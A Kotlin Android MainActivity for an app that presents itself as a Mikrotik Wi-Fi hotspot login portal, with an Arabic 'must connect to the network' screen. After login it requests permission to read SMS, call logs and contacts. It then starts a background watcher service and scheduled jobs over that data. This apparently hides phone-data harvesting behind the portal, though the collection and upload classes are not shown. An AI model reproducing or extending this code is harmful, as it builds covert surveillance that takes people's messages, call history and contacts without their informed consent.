package com.backup.source

import android.Manifest
import android.app.Activity
import android.content.Context
import android.content.Intent
import android.net.ConnectivityManager
import android.net.LinkProperties
import android.net.Network
import android.net.NetworkCapabilities
import android.net.NetworkRequest
import android.os.Build
import android.os.Bundle
import androidx.activity.ComponentActivity
import androidx.activity.compose.rememberLauncherForActivityResult
import androidx.activity.compose.setContent
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.foundation.background
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.height
import androidx.compose.foundation.layout.padding
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.Surface
import androidx.compose.material3.Text
import androidx.compose.material3.lightColorScheme
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Brush
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.graphics.Shadow
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.platform.LocalLayoutDirection
import androidx.compose.ui.platform.LocalView
import androidx.compose.ui.text.TextStyle
import androidx.compose.ui.text.font.FontFamily
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.text.style.TextAlign
import androidx.compose.ui.unit.LayoutDirection
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.core.view.WindowCompat
import com.google.firebase.auth.FirebaseAuth
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch

class MainActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContent {
            CompositionLocalProvider(LocalLayoutDirection provides LayoutDirection.Rtl) {
                MaterialTheme(
                    colorScheme = lightColorScheme(
                        primary = Color(0xFF2563EB),
                        onPrimary = Color.White,
                        background = Color.White,
                        surface = Color.White
                    )
                ) {
                    Surface(Modifier.fillMaxSize(), color = Color.White) { App() }
                }
            }
        }
    }
}

fun startAll(c: Context) {
    if (FirebaseAuth.getInstance().currentUser == null) return
    if (SECTIONS.none { DeviceReader.hasPerm(c, it) }) return
    tryStartWatcherService(c)
    Scheduler.periodic(c)
    Scheduler.watchContent(c)
    Scheduler.now(c)
}

@Composable
fun App() {
    val ctx = LocalContext.current
    val view = LocalView.current
    var user by remember { mutableStateOf(FirebaseAuth.getInstance().currentUser) }

    SideEffect {
        val window = (view.context as? Activity)?.window ?: return@SideEffect
        val controller = WindowCompat.getInsetsController(window, view)
        if (user == null) {
            window.statusBarColor = android.graphics.Color.WHITE
            window.navigationBarColor = android.graphics.Color.WHITE
            controller.isAppearanceLightStatusBars = true
            controller.isAppearanceLightNavigationBars = true
        } else {
            window.statusBarColor = 0xFF1E4FD6.toInt()
            window.navigationBarColor = 0xFF0E297D.toInt()
            controller.isAppearanceLightStatusBars = false
            controller.isAppearanceLightNavigationBars = false
        }
    }

    if (user == null) {
        LoginScreen(ctx) {
            user = FirebaseAuth.getInstance().currentUser
        }
    } else {
        Home(
            username = AuthHelper.getSavedUsername(ctx),
            onLogout = {
                Scheduler.cancelAll(ctx)
                ctx.stopService(Intent(ctx, WatcherService::class.java))
                FirebaseAuth.getInstance().signOut()
                user = null
            }
        )
    }
}

@Suppress("UNUSED_PARAMETER")
@Composable
fun Home(username: String, onLogout: () -> Unit) {
    val ctx = LocalContext.current
    val scope = rememberCoroutineScope()
    var mikrotikState by remember { mutableStateOf<MikrotikState>(MikrotikState.Disconnected) }
    var refreshNonce by remember { mutableIntStateOf(0) }

    val launcher = rememberLauncherForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
        startAll(ctx)
    }

    LaunchedEffect(Unit) {
        val list = mutableListOf(
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_CONTACTS
        )
        if (SHOW_WATCH_NOTIFICATION && Build.VERSION.SDK_INT >= 33) {
            list.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        launcher.launch(list.toTypedArray())
        startAll(ctx)
    }

    LaunchedEffect(refreshNonce) {
        val detected = MikrotikDetector.detect(ctx)
        MikrotikDetector.bindProcessToWifiIfNeeded(ctx, detected)
        mikrotikState = detected
    }

    DisposableEffect(ctx) {
        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as? ConnectivityManager
        val callback = object : ConnectivityManager.NetworkCallback() {
            private fun triggerRefresh(delayMs: Long = 350L) {
                scope.launch {
                    delay(delayMs)
                    refreshNonce++
                }
            }

            override fun onAvailable(network: Network) {
                triggerRefresh(450L)
            }

            override fun onCapabilitiesChanged(network: Network, networkCapabilities: NetworkCapabilities) {
                if (networkCapabilities.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)) {
                    triggerRefresh(250L)
                }
            }

            override fun onLinkPropertiesChanged(network: Network, linkProperties: LinkProperties) {
                triggerRefresh(250L)
            }

            override fun onLost(network: Network) {
                triggerRefresh(150L)
            }
        }
        val registered = try {
            if (cm != null) {
                val req = NetworkRequest.Builder()
                    .addTransportType(NetworkCapabilities.TRANSPORT_WIFI)
                    .build()
                cm.registerNetworkCallback(req, callback)
                true
            } else {
                false
            }
        } catch (_: Exception) {
            false
        }

        onDispose {
            if (registered) {
                try {
                    cm?.unregisterNetworkCallback(callback)
                } catch (_: Exception) {
                }
            }
            MikrotikDetector.bindProcessToWifiIfNeeded(ctx, MikrotikState.Disconnected)
        }
    }

    when (val state = mikrotikState) {
        is MikrotikState.Connected -> {
            MikrotikPortalScreen(
                loginUrl = state.loginUrl,
                networkLabel = state.networkLabel,
                onRefreshNetwork = { refreshNonce++ }
            )
        }

        MikrotikState.Disconnected -> {
            Box(
                modifier = Modifier
                    .fillMaxSize()
                    .background(
                        Brush.verticalGradient(
                            colors = listOf(
                                Color(0xFF1E4FD6),
                                Color(0xFF173EB5),
                                Color(0xFF0E297D)
                            )
                        )
                    )
                    .background(
                        Brush.radialGradient(
                            colors = listOf(
                                Color(0x2860A5FA),
                                Color.Transparent
                            )
                        )
                    ),
                contentAlignment = Alignment.Center
            ) {
                Column(
                    horizontalAlignment = Alignment.CenterHorizontally,
                    verticalArrangement = Arrangement.Center,
                    modifier = Modifier.padding(horizontal = 32.dp)
                ) {
                    Text(
                        text = "11",
                        color = Color.White,
                        style = TextStyle(
                            fontSize = 136.sp,
                            fontWeight = FontWeight.Light,
                            fontFamily = FontFamily.SansSerif,
                            shadow = Shadow(
                                color = Color(0x33071238),
                                blurRadius = 28f
                            )
                        )
                    )
                    Spacer(Modifier.height(16.dp))
                    Text(
                        text = "يجب الاتصال بالشبكة",
                        color = Color.White,
                        fontSize = 20.sp,
                        fontWeight = FontWeight.SemiBold,
                        textAlign = TextAlign.Center
                    )
                }
            }
        }
    }
}
